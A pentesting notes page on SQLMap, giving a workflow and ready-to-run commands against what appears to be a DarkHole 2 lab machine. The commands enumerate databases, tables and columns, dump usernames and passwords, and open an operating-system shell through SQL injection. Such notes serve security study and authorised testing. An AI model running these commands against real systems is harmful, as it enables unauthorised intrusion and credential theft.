---
description: >-
  SQLMap penetration testing notes for SQL injection detection, DBMS fingerprinting, database enumeration, table and column discovery, data dumping, cookie-based testing, risk and level tuning, OS shell workflows, SQLite testing, and manual SQL injection validation.
icon: database
tags:
  - sqlmap
  - sql-injection
  - database-enumeration
  - dbms-fingerprinting
  - union-sql-injection
  - sqlite-injection
  - mysql-injection
  - data-dumping
  - os-shell
  - cookie-testing
  - burp-suite-request
  - manual-sql-injection
  - web-application-pentesting
  - database-extraction
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# SQLMap Usage

{% hint style="info" %}
**SQLMap** is an open-source penetration testing tool specifically designed to detect and exploit SQL injection vulnerabilities in web applications. It automates the process of detecting and exploiting SQL vulnerabilities by interacting with the underlying databases. SQLMap is used by IT security professionals and security researchers to assess the security of web applications by identifying and exploiting SQL-related security vulnerabilities.
{% endhint %}

## SQLMap Workflow

1. Capture or build the vulnerable request, including cookies, headers, and the injectable parameter.
2. Fingerprint the DBMS when possible and tune `--risk`, `--level`, and `--dbms` only after confirming behavior.
3. Enumerate databases, tables, columns, and target records with the smallest query scope that proves impact.
4. Dump only the data required for the assessment objective and preserve the exact command line for reporting.
5. Validate the finding manually when the report needs a minimal proof of concept without automation.

## Common SQLMap Operations

## List databases:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --dbs --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../../.gitbook/assets/image (2007).png" alt=""><figcaption></figcaption></figure>

## Search tables in a given database:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --tables --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../../.gitbook/assets/image (2008).png" alt=""><figcaption></figcaption></figure>

## Find columns in a specific table:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --columns --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../../.gitbook/assets/image (2009).png" alt=""><figcaption></figcaption></figure>

## Dump users and passwords from the "users" table:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --columns --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" -T users -C username,password --dump
```

<figure><img src="../../../.gitbook/assets/image (2010).png" alt=""><figcaption></figcaption></figure>

## Interactive Console:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" --os-shell --batch
```

## Interesting parameters:

#### Set the attack risk and depth:

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" --dbms mysql --risk 3 --level 4
```

#### If we know the type of database with the parameter:

<pre class="language-bash"><code class="lang-bash"><strong>--dbms mysql
</strong></code></pre>

#### To test all types of attacks without request every time:

```bash
--batch
```

### All Notes

<table><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="sql-injection-sqlmap-and-manual-testing.md">SQL Injection with SQLMap and Manual Testing</a></td></tr><tr><td><a href="injection-sql-sqlite-sqlmap.md">SQLite SQL Injection with SQLMap</a></td></tr></tbody></table>


<table><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="sql-injection-sqlmap-and-manual-testing.md">SQL Injection with SQLMap and Manual Testing</a></td></tr><tr><td><a href="injection-sql-sqlite-sqlmap.md">SQLite SQL Injection with SQLMap</a></td></tr></tbody></table>
